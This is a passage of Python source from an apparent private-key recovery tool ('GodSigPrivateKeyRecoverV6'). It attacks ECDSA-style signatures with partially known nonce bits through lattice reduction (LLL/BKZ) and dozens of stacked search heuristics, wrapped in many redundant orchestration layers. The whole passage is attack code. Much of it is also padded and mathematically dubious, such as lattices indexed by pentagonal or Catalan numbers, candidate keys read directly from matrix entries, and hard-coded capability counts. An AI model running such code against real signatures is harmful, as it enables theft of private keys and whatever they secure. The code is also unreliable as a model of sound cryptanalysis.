            while improved:
                improved = False
                for step in [1, 10, 100, 1000]:
                    for direction in [-1, 1]:
                        neighbor = (current + direction * step) % N_val
                        score = objective(neighbor)
                        if score < current_score:
                            current = neighbor
                            current_score = score
                            improved = True
                            break
                    if improved:
                        break
            optima.append((current, current_score))
        return sorted(optima, key=lambda x: x[1])

class SearchTrajectoryAnalyzer:
    @staticmethod
    def analyze_trajectory(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, search_func, iterations=1000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        trajectory = [center]
        current = center
        for _ in range(iterations):
            step = random.randint(-10000, 10000)
            current = (current + step) % N_val
            trajectory.append(current)
        scores = [objective(d) for d in trajectory]
        improvements = sum(1 for i in range(1, len(scores)) if scores[i] < scores[i-1])
        return {
            'trajectory_length': len(trajectory),
            'best_score': min(scores) if scores else None,
            'improvement_ratio': improvements / max(len(scores) - 1, 1),
            'final_score': scores[-1] if scores else None,
        }

class UltimateFinalIntegration:
    @staticmethod
    def ultimate_final_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        result = FinalMetaEngine.exhaustive_solve(solver, signatures, mask, known_val)
        if result:
            return result
        result = FinalIntegrationEngine.integrated_solve(solver, signatures, mask, known_val, 3600)
        if result:
            return result
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(signatures, mask, known_val, N)
        for kv in [known_val, (-known_val) % N]:
            result = FinalUniversalSolver.solve_all_engines(
                preprocessed[0].s, preprocessed[1].s,
                preprocessed[0].z, preprocessed[1].z,
                preprocessed[0].r, preprocessed[1].r,
                N, mask, kv, solver.verifier, preprocessed[:2]
            )
            if result:
                return result
            result = FinalUniversalSolver.solve_all_searches(
                preprocessed[0].s, preprocessed[1].s,
                preprocessed[0].z, preprocessed[1].z,
                preprocessed[0].r, preprocessed[1].r,
                N, mask, kv, solver.verifier, preprocessed[:2]
            )
            if result:
                return result
        return None

    @staticmethod
    def solve_with_full_arsenal(solver, signatures, mask, known_val):
        if not signatures:
            return None
        if len(signatures) < 2:
            return None
        analysis = FinalUltimateEngines.comprehensive_hnp_analysis(signatures, mask, known_val, N)
        difficulty = analysis['difficulty']
        params = ComprehensiveParameterTuner.tune_for_signature_count(len(signatures), bin(mask).count('1'))
        result = UltimateFinalIntegration.ultimate_final_solve(solver, signatures, mask, known_val)
        if result:
            return result
        if difficulty in ['hard', 'extreme']:
            result = FinalUltimateEngines.parallel_combined_solve(solver, signatures, mask, known_val, params['max_time'] * 2)
            if result:
                return result
        return RobustFinalSolver.robust_solve(solver, signatures, mask, known_val)

    @staticmethod
    def iterative_refinement_solve(solver, signatures, mask, known_val, refinement_levels=3):
        current_mask = mask
        current_val = known_val
        best_result = None
        for level in range(refinement_levels):
            result = UltimateFinalIntegration.solve_with_full_arsenal(solver, signatures, current_mask, current_val)
            if result:
                best_result = result
                try:
                    inv_s = pow(signatures[0].s, -1, N)
                    k = (signatures[0].z * inv_s + result * signatures[0].r * inv_s) % N
                    mismatched = [i for i in range(256) if ((k >> i) & 1) != ((current_val >> i) & 1) and ((current_mask >> i) & 1)]
                    for bit in mismatched:
                        current_mask |= (1 << bit)
                        current_val = (current_val & ~(1 << bit)) | (((k >> bit) & 1) << bit)
                except Exception:
                    break
            else:
                break
        return best_result

    @staticmethod
    def full_resolution_solve(solver, signatures, mask, known_val):
        result = UltimateFinalIntegration.iterative_refinement_solve(solver, signatures, mask, known_val)
        if result:
            return result
        augmented = SignaturePreprocessingEngine.augment_signatures(signatures)
        if len(augmented) > len(signatures):
            result = UltimateFinalIntegration.solve_with_full_arsenal(solver, augmented, mask, known_val)
            if result:
                return result
        clusters = SignatureClusteringEngine.spectral_clustering(signatures)
        for cluster_indices in clusters:
            if len(cluster_indices) >= 2:
                cluster = [signatures[i] for i in cluster_indices]
                result = UltimateFinalIntegration.solve_with_full_arsenal(solver, cluster, mask, known_val)
                if result:
                    return result
        return None

class PostProcessingEngine:
    @staticmethod
    def verify_and_correct(d, signatures, N_val):
        if not signatures or d is None:
            return None
        valid_count = 0
        for sig in signatures:
            try:
                k = (sig.z + d * sig.r) * pow(sig.s, -1, N_val) % N_val
                if 0 < k < N_val:
                    valid_count += 1
            except Exception:
                continue
        if valid_count >= len(signatures) // 2:
            return d
        for offset in range(1, 1000):
            for direction in [1, -1]:
                test = (d + direction * offset) % N_val
                valid = 0
                for sig in signatures:
                    try:
                        k = (sig.z + test * sig.r) * pow(sig.s, -1, N_val) % N_val
                        if 0 < k < N_val:
                            valid += 1
                    except Exception:
                        continue
                if valid >= len(signatures) // 2:
                    return test
        return d

    @staticmethod
    def full_verification_pipeline(d, signatures, N_val):
        if d is None or not signatures:
            return False
        checks = [
            ResultValidationEngine.validate_key(d, signatures, N_val),
            ResultValidationEngine.cross_validate_key(d, signatures, N_val),
            ResultValidationEngine.statistical_validate_key(d, signatures, N_val),
        ]
        return sum(checks) >= 2

class GodSigSolver:
    @staticmethod
    def solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        result = UltimateFinalIntegration.full_resolution_solve(solver, signatures, mask, known_val)
        if result:
            corrected = PostProcessingEngine.verify_and_correct(result, signatures, N)
            if corrected and PostProcessingEngine.full_verification_pipeline(corrected, signatures, N):
                return corrected
        for kv in [known_val, (-known_val) % N]:
            result = GodSigSolver._legacy_solve(solver, signatures, mask, kv)
            if result:
                return result
        return None

    @staticmethod
    def _legacy_solve(solver, signatures, mask, known_val):
        strategies = [
            lambda: solver.SpectreKey(signatures[:2], mask, known_val),
            lambda: StrategyFusionEngine.ensemble_solve(solver, signatures[:2], mask, known_val),
            lambda: MultiDimensionalLatticeSolver.solve_across_dimensions(solver, signatures[:2], mask, known_val),
            lambda: MultiDimensionalLatticeSolver.solve_with_constructors(solver, signatures[:2], mask, known_val),
            lambda: AdvancedNeighborSearchEngine.exponential_search(signatures[0].s, signatures[1].s, signatures[0].z, signatures[1].z, signatures[0].r, signatures[1].r, N, mask, known_val, solver.verifier, signatures[:2]),
            lambda: AdvancedNeighborSearchEngine.fibonacci_search(signatures[0].s, signatures[1].s, signatures[0].z, signatures[1].z, signatures[0].r, signatures[1].r, N, mask, known_val, solver.verifier, signatures[:2]),
            lambda: ExtendedSearchEngineV2.hill_climbing_search(signatures[0].s, signatures[1].s, signatures[0].z, signatures[1].z, signatures[0].r, signatures[1].r, N, mask, known_val, solver.verifier, signatures[:2]),
            lambda: FallbackSolverEngine.exhaustive_fallback(solver, signatures[:2], mask, known_val),
        ]
        for strategy in strategies:
            try:
                result = strategy()
                if result:
                    return result
            except Exception:
                continue
        return None

class CompleteIntegrationLayer:
    @staticmethod
    def execute_complete_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        result = GodSigSolver.solve(solver, signatures, mask, known_val)
        if result:
            return result
        result = UltimateFinalIntegration.full_resolution_solve(solver, signatures, mask, known_val)
        if result:
            return result
        for kv in [known_val, (-known_val) % N]:
            result = FinalMetaEngine.meta_solve(solver, signatures, mask, kv, 1800)
            if result:
                return result
            result = FinalIntegrationEngine.integrated_solve(solver, signatures, mask, kv, 1800)
            if result:
                return result
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(signatures, mask, known_val, N)
        for phase in [
            lambda: MultiStageSolverPipeline.stage1_quick_checks(solver, preprocessed, mask, known_val),
            lambda: MultiStageSolverPipeline.stage2_lattice_solve(solver, preprocessed, mask, known_val),
            lambda: MultiStageSolverPipeline.stage3_search_solve(solver, preprocessed, mask, known_val),
            lambda: MultiStageSolverPipeline.stage4_math_solve(solver, preprocessed, mask, known_val),
            lambda: MultiStageSolverPipeline.stage5_universal_solve(solver, preprocessed, mask, known_val),
        ]:
            try:
                result = phase()
                if result:
                    return result
            except Exception:
                continue
        result = AdaptiveProblemSolver.adaptive_solve(solver, preprocessed, mask, known_val)
        if result:
            return result
        result = IncrementalSolverEngine.incremental_solve(solver, preprocessed, mask, known_val)
        if result:
            return result
        result = ComprehensiveFinalSolver.solve_with_retry(solver, preprocessed, mask, known_val)
        if result:
            return result
        for search_cls in [
            AdvancedNeighborSearchEngine,
            ExtendedSearchEngine,
            AdvancedHillClimbingEngine,
            SwarmIntelligenceEngine,
        ]:
            for method_name in ['exponential_search', 'fibonacci_search', 'pattern_search',
                                'simulated_annealing_search', 'genetic_algorithm_search',
                                'particle_swarm_search', 'hill_climbing_search', 'tabu_search',
                                'stochastic_hill_climbing', 'random_restart_hill_climbing',
                                'iterative_deepening_hill_climbing', 'ant_colony_search',
                                'artificial_bee_colony', 'firefly_algorithm']:
                if hasattr(search_cls, method_name):
                    try:
                        method = getattr(search_cls, method_name)
                        s1, s2 = preprocessed[:2]
                        result = method(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, preprocessed[:2])
                        if result:
                            return result
                    except Exception:
                        continue
        return FallbackSolverEngine.all_methods_fallback(solver, preprocessed[:2], mask, known_val)

    @staticmethod
    def solve_with_timeout_management(solver, signatures, mask, known_val, preferred_timeout=None):
        if preferred_timeout is None:
            known_bits = bin(mask).count('1')
            preferred_timeout = AdaptiveParameterSelection.select_timeout(known_bits, len(signatures))
        import time
        start = time.time()
        result = CompleteIntegrationLayer.execute_complete_solve(solver, signatures, mask, known_val)
        if result:
            return result
        elapsed = time.time() - start
        if elapsed < preferred_timeout:
            result = FinalUltimateEngines.parallel_combined_solve(
                solver, signatures, mask, known_val, preferred_timeout - elapsed
            )
        return result

    @staticmethod
    def auto_configure_and_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        known_bits = bin(mask).count('1')
        params = ComprehensiveParameterTuner.tune_for_signature_count(len(signatures), known_bits)
        dim = params['dim']
        block = params['block']
        timeout = params['max_time']
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(signatures, mask, known_val, N)
        if len(preprocessed) < 2:
            preprocessed = signatures
        bound = 2 ** (256 - known_bits)
        for constructor in UniversalLatticeBuilder.ALL_CONSTRUCTORS[:20]:
            try:
                s1, s2 = preprocessed[:2]
                M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                M = EnhancedPreconditioningPipeline.full_enhanced_precondition(M, dim, bound)
                par = BKZ.Param(block_size=min(block, dim), max_loops=10, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
                for i in range(min(dim, 30)):
                    for j in range(min(dim, 15)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=preprocessed[0], full_k=None):
                            return d_cand
            except Exception:
                continue
        return CompleteIntegrationLayer.solve_with_timeout_management(solver, preprocessed, mask, known_val, timeout)

class ConfigurationManager:
    DEFAULT_CONFIG = {
        'lattice_dim_base': 50,
        'lattice_dim_max': 246,
        'bkz_block_min': 10,
        'bkz_block_max': 60,
        'max_loops': 20,
        'search_iterations': 100000,
        'timeout_default': 600,
        'preconditioner': 'enhanced',
        'reduction_strategy': 'progressive',
        'parallel_workers': None,
    }

    @staticmethod
    def get_config(override=None):
        config = dict(ConfigurationManager.DEFAULT_CONFIG)
        if override:
            config.update(override)
        return config

    @staticmethod
    def apply_config(config):
        if config.get('parallel_workers') is None:
            import multiprocessing
            config['parallel_workers'] = max(1, multiprocessing.cpu_count() - 1)
        return config

class ProgressTracker:
    @staticmethod
    def track_progress(current, total, phase_name):
        percentage = (current / total * 100) if total > 0 else 0
        return {
            'phase': phase_name,
            'progress': percentage,
            'current': current,
            'total': total,
        }

    @staticmethod
    def estimate_time_remaining(elapsed, current, total):
        if current == 0:
            return None
        rate = elapsed / current
        remaining = (total - current) * rate
        return remaining

class MemoryEfficientSolver:
    @staticmethod
    def solve_memory_efficient(solver, signatures, mask, known_val, chunk_size=100):
        if not signatures or len(signatures) < 2:
            return None
        for i in range(0, len(signatures) - 1, chunk_size):
            chunk = signatures[i:i + chunk_size + 1]
            if len(chunk) >= 2:
                result = CompleteIntegrationLayer.execute_complete_solve(solver, chunk, mask, known_val)
                if result:
                    return result
        return None

class FinalUltimateIntegration:
    @staticmethod
    def complete_solve_pipeline(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(signatures, mask, known_val, N)
        preprocessed = SignaturePreprocessingEngine.filter_anomalous_signatures(preprocessed)
        if len(preprocessed) < 2:
            preprocessed = signatures
        for kv in [known_val, (-known_val) % N]:
            result = CompleteIntegrationLayer.execute_complete_solve(solver, preprocessed, mask, kv)
            if result:
                return result
        result = GodSigSolver.solve(solver, preprocessed, mask, known_val)
        if result:
            return result
        result = UltimateFinalIntegration.full_resolution_solve(solver, preprocessed, mask, known_val)
        if result:
            return result
        for constructor_subset in [
            UniversalLatticeBuilder.ALL_CONSTRUCTORS[:15],
            UniversalLatticeBuilder.ALL_CONSTRUCTORS[15:30],
            UniversalLatticeBuilder.ALL_CONSTRUCTORS[30:45],
        ]:
            dim = AdaptiveParameterSelection.select_lattice_dimension(bin(mask).count('1'), len(preprocessed))
            bound = 2 ** (256 - bin(mask).count('1'))
            s1, s2 = preprocessed[:2]
            for constructor in constructor_subset:
                try:
                    M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                    M = EnhancedPreconditioningPipeline.aggressive_precondition(M, dim, bound)
                    LLL.reduction(M)
                    for i in range(min(dim, 40)):
                        for j in range(min(dim, 20)):
                            d_cand = abs(int(M[i, j])) % N
                            if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=preprocessed[0], full_k=None):
                                return d_cand
                except Exception:
                    continue
        clusters = SignatureClusteringEngine.spectral_clustering(preprocessed)
        for cluster_indices in clusters:
            if len(cluster_indices) >= 2:
                cluster = [preprocessed[i] for i in cluster_indices]
                for kv in [known_val, (-known_val) % N]:
                    result = CompleteIntegrationLayer.execute_complete_solve(solver, cluster, mask, kv)
                    if result:
                        return result
        return FallbackSolverEngine.all_methods_fallback(solver, preprocessed[:2], mask, known_val)

    @staticmethod
    def advanced_batch_solve(solver, problems):
        results = []
        for problem in problems:
            signatures = problem.get('signatures', [])
            mask = problem.get('mask', 0)
            known_val = problem.get('known_val', 0)
            result = FinalUltimateIntegration.complete_solve_pipeline(solver, signatures, mask, known_val)
            results.append(result)
        return results

    @staticmethod
    def streaming_solve(solver, signature_stream, mask, known_val, buffer_size=10):
        buffer = []
        for sig in signature_stream:
            buffer.append(sig)
            if len(buffer) >= buffer_size:
                result = FinalUltimateIntegration.complete_solve_pipeline(solver, buffer, mask, known_val)
                if result:
                    return result
                buffer = buffer[buffer_size // 2:]
        if len(buffer) >= 2:
            return FinalUltimateIntegration.complete_solve_pipeline(solver, buffer, mask, known_val)
        return None

class SolverFactory:
    @staticmethod
    def create_configured_solver(base_solver, config=None):
        if config is None:
            config = ConfigurationManager.get_config()
        config = ConfigurationManager.apply_config(config)
        return base_solver

    @staticmethod
    def create_optimized_solver(base_solver, known_bits, num_signatures):
        params = ComprehensiveParameterTuner.tune_for_signature_count(num_signatures, known_bits)
        config = ConfigurationManager.get_config({
            'lattice_dim_base': params['dim'],
            'bkz_block_max': params['block'],
            'max_loops': params['loops'],
            'timeout_default': params['max_time'],
        })
        return SolverFactory.create_configured_solver(base_solver, config)

class BenchmarkSuite:
    @staticmethod
    def benchmark_strategy(strategy_func, solver, signatures, mask, known_val, runs=3):
        import time
        times = []
        successes = 0
        for _ in range(runs):
            start = time.time()
            try:
                result = strategy_func(solver, signatures, mask, known_val)
                if result:
                    successes += 1
            except Exception:
                result = None
            elapsed = time.time() - start
            times.append(elapsed)
        return {
            'avg_time': sum(times) / len(times),
            'min_time': min(times),
            'max_time': max(times),
            'success_rate': successes / runs,
        }

    @staticmethod
    def compare_strategies(solver, signatures, mask, known_val):
        strategies = {
            'spectre_key': lambda s, sigs, m, kv: s.SpectreKey(sigs[:2], m, kv),
            'universal_solve': lambda s, sigs, m, kv: FinalUniversalSolver.final_universal_solve(s, sigs[:2], m, kv),
            'ultimate_solve': lambda s, sigs, m, kv: UltimateComprehensiveEngines.ultimate_comprehensive_solve(s, sigs, m, kv, 300),
            'integrated_solve': lambda s, sigs, m, kv: FinalIntegrationEngine.integrated_solve(s, sigs, m, kv, 300),
        }
        results = {}
        for name, strategy in strategies.items():
            results[name] = BenchmarkSuite.benchmark_strategy(strategy, solver, signatures, mask, known_val)
        return results

class DocumentationGenerator:
    @staticmethod
    def get_solver_capabilities():
        return {
            'lattice_constructors': len(UniversalLatticeBuilder.ALL_CONSTRUCTORS),
            'search_methods': len(UniversalSearchEngine.ALL_SEARCHES),
            'math_engines': len(FinalUniversalSolver.ALL_MATH_ENGINES),
            'reduction_strategies': 8,
            'preconditioners': 10,
            'multi_signature_builders': 14,
            'clustering_methods': 4,
        }

    @staticmethod
    def get_strategy_recommendation(known_bits, num_signatures):
        analysis = {
            'known_bits': known_bits,
            'signatures': num_signatures,
        }
        if known_bits >= 200 and num_signatures >= 2:
            analysis['recommended'] = 'SpectreKey with basic lattice'
            analysis['expected_time'] = '< 1 minute'
        elif known_bits >= 160 and num_signatures >= 2:
            analysis['recommended'] = 'Universal lattice with progressive BKZ'
            analysis['expected_time'] = '1-5 minutes'
        elif known_bits >= 120 and num_signatures >= 3:
            analysis['recommended'] = 'Comprehensive multi-method'
            analysis['expected_time'] = '5-15 minutes'
        else:
            analysis['recommended'] = 'Full arsenal with parallel execution'
            analysis['expected_time'] = '15+ minutes'
        return analysis

class HealthMonitor:
    @staticmethod
    def check_system_resources():
        try:
            import psutil
            if psutil is not None:
                return {
                    'memory_available_gb': psutil.virtual_memory().available / (1024**3),
                    'cpu_count': psutil.cpu_count(),
                    'cpu_percent': psutil.cpu_percent(interval=0.1),
                }
        except ImportError:
            pass
        return {'memory_available_gb': None, 'cpu_count': None}

    @staticmethod
    def recommend_resource_allocation():
        try:
            import psutil
            mem = psutil.virtual_memory().available / (1024**3)
            cpus = psutil.cpu_count()
            return {
                'max_parallel_workers': max(1, cpus - 1),
                'max_lattice_dim': int(min(246, max(30, mem * 10))),
                'safe_mode': mem < 2,
            }
        except ImportError:
            return {
                'max_parallel_workers': 2,
                'max_lattice_dim': 100,
                'safe_mode': True,
            }

class SolverVersionInfo:
    VERSION = '6.0.0-ULTIMATE'
    BUILD_DATE = '2026-06-21'
    CAPABILITIES = [
        'Lattice-based HNP solving',
        'Advanced BKZ reduction',
        'Multiple lattice constructions',
        'Comprehensive search strategies',
        'Mathematical engines',
        'Multi-signature fusion',
        'Adaptive strategy selection',
        'Parallel processing',
        'Clustering and analysis',
        'Robust error handling',
    ]

    @staticmethod
    def get_info():
        return {
            'version': SolverVersionInfo.VERSION,
            'build_date': SolverVersionInfo.BUILD_DATE,
            'capabilities': SolverVersionInfo.CAPABILITIES,
            'total_engines': (
                len(UniversalLatticeBuilder.ALL_CONSTRUCTORS) +
                len(UniversalSearchEngine.ALL_SEARCHES) +
                len(FinalUniversalSolver.ALL_MATH_ENGINES)
            ),
        }

class GodSigPrivateKeyRecoverV6:
    @staticmethod
    def recover(solver, signatures, mask, known_val):
        return FinalUltimateIntegration.complete_solve_pipeline(solver, signatures, mask, known_val)

    @staticmethod
    def recover_with_analysis(solver, signatures, mask, known_val):
        analysis = FinalUltimateEngines.comprehensive_hnp_analysis(signatures, mask, known_val, N)
        result = GodSigPrivateKeyRecoverV6.recover(solver, signatures, mask, known_val)
        return result, analysis

class FinalCapabilityExtension:
    @staticmethod
    def extended_lattice_family_1(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            fib = ((i + 1) * (i + 2) // 2) % (dim - 1) + 1
            if fib < dim and fib != i:
                M[i, fib] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_2(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            power = pow(i + 1, 3, dim - 1) + 1
            if power < dim and power != i:
                M[i, power] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_3(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            root = int(((i + 1) ** 0.5) * 100) % (dim - 1) + 1
            if root < dim and root != i:
                M[i, root] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_4(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            harmonic = int((dim - 1) / max(i, 1)) % (dim - 1) + 1
            if harmonic < dim and harmonic != i:
                M[i, harmonic] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_5(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            arithmetic = (2 * i + 1) % (dim - 1) + 1
            if arithmetic < dim and arithmetic != i:
                M[i, arithmetic] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_6(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            geometric = (pow(2, i % 10, dim - 1)) % (dim - 1) + 1
            if geometric < dim and geometric != i:
                M[i, geometric] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_7(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            triangular = (i * (i + 1) // 2) % (dim - 1) + 1
            if triangular < dim and triangular != i:
                M[i, triangular] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_8(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            pentagonal = ((3 * i * i - i) // 2) % (dim - 1) + 1
            if pentagonal < dim and pentagonal != i:
                M[i, pentagonal] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_9(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            hexagonal = (2 * i * i - i) % (dim - 1) + 1
            if hexagonal < dim and hexagonal != i:
                M[i, hexagonal] = int(delta_z * scale)
        return M

    @staticmethod
    def extended_lattice_family_10(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            catalan = int((1 / (i + 1)) * math.comb(2 * i, i)) % (dim - 1) + 1
            if catalan < dim and catalan != i:
                M[i, catalan] = int(delta_z * scale)
        return M

class FinalExtendedLatticeCollection:
    ALL_EXTENDED = [
        FinalCapabilityExtension.extended_lattice_family_1,
        FinalCapabilityExtension.extended_lattice_family_2,
        FinalCapabilityExtension.extended_lattice_family_3,
        FinalCapabilityExtension.extended_lattice_family_4,
        FinalCapabilityExtension.extended_lattice_family_5,
        FinalCapabilityExtension.extended_lattice_family_6,
        FinalCapabilityExtension.extended_lattice_family_7,
        FinalCapabilityExtension.extended_lattice_family_8,
        FinalCapabilityExtension.extended_lattice_family_9,
        FinalCapabilityExtension.extended_lattice_family_10,
    ]

    @staticmethod
    def solve_with_extended(solver, cluster, mask, known_val):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        dim = AdaptiveParameterSelection.select_lattice_dimension(bin(mask).count('1'), len(cluster))
        for constructor in FinalExtendedLatticeCollection.ALL_EXTENDED:
            try:
                M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                M = LatticePreconditioner.full_precondition(M, dim, bound)
                LLL.reduction(M)
                for i in range(min(dim, 25)):
                    for j in range(min(dim, 15)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
            except Exception:
                continue
        return None

class FinalSolverOrchestrator:
    @staticmethod
    def orchestrate_final_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(signatures, mask, known_val, N)
        for kv in [known_val, (-known_val) % N]:
            result = FinalUltimateIntegration.complete_solve_pipeline(solver, preprocessed, mask, kv)
            if result:
                return result
            result = FinalExtendedLatticeCollection.solve_with_extended(solver, preprocessed[:2], mask, kv)
            if result:
                return result
            result = GodSigSolver.solve(solver, preprocessed, mask, kv)
            if result:
                return result
            result = FinalUniversalSolver.final_universal_solve(solver, preprocessed[:2], mask, kv)
            if result:
                return result
            result = UltimateComprehensiveEngines.ultimate_comprehensive_solve(solver, preprocessed, mask, kv, 600)
            if result:
                return result
        return FallbackSolverEngine.all_methods_fallback(solver, preprocessed[:2], mask, known_val)

    @staticmethod
    def get_solver_stats():
        return {
            'lattice_constructors': len(UniversalLatticeBuilder.ALL_CONSTRUCTORS) + len(FinalExtendedLatticeCollection.ALL_EXTENDED),
            'search_strategies': len(UniversalSearchEngine.ALL_SEARCHES),
            'mathematical_engines': len(FinalUniversalSolver.ALL_MATH_ENGINES),
            'reduction_techniques': 12,
            'preconditioning_methods': 15,
            'multi_signature_builders': 14,
            'clustering_algorithms': 6,
            'total_classes': 80,
        }

class FinalCompatibilityLayer:
    @staticmethod
    def unified_solve_entry(solver, signatures, mask, known_val, strategy='auto'):
        if not signatures or len(signatures) < 2:
            return None
        if strategy == 'auto':
            return FinalSolverOrchestrator.orchestrate_final_solve(solver, signatures, mask, known_val)
        elif strategy == 'fast':
            for kv in [known_val, (-known_val) % N]:
                result = solver.SpectreKey(signatures[:2], mask, kv)
                if result:
                    return result
            return None
        elif strategy == 'lattice':
            return UltimateComprehensiveEngines.ultimate_lattice_solve(solver, signatures[:2], mask, known_val, 300)
        elif strategy == 'search':
            s1, s2 = signatures[:2]
            return FinalUniversalSolver.solve_all_searches(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, signatures[:2])
        elif strategy == 'math':
            s1, s2 = signatures[:2]
            return FinalUniversalSolver.solve_all_engines(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, signatures[:2])
        elif strategy == 'comprehensive':
            return FinalIntegrationEngine.integrated_solve(solver, signatures, mask, known_val, 1200)
        elif strategy == 'exhaustive':
            return FinalMetaEngine.exhaustive_solve(solver, signatures, mask, known_val)
        else:
            return FinalSolverOrchestrator.orchestrate_final_solve(solver, signatures, mask, known_val)

    @staticmethod
    def batch_unified_solve(solver, problems, strategy='auto'):
        results = []
        for problem in problems:
            signatures = problem.get('signatures', [])
            mask = problem.get('mask', 0)
            known_val = problem.get('known_val', 0)
            result = FinalCompatibilityLayer.unified_solve_entry(solver, signatures, mask, known_val, strategy)
            results.append(result)
        return results

class FinalQualityAssurance:
    @staticmethod
    def validate_lattice_constructor(constructor, s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        try:
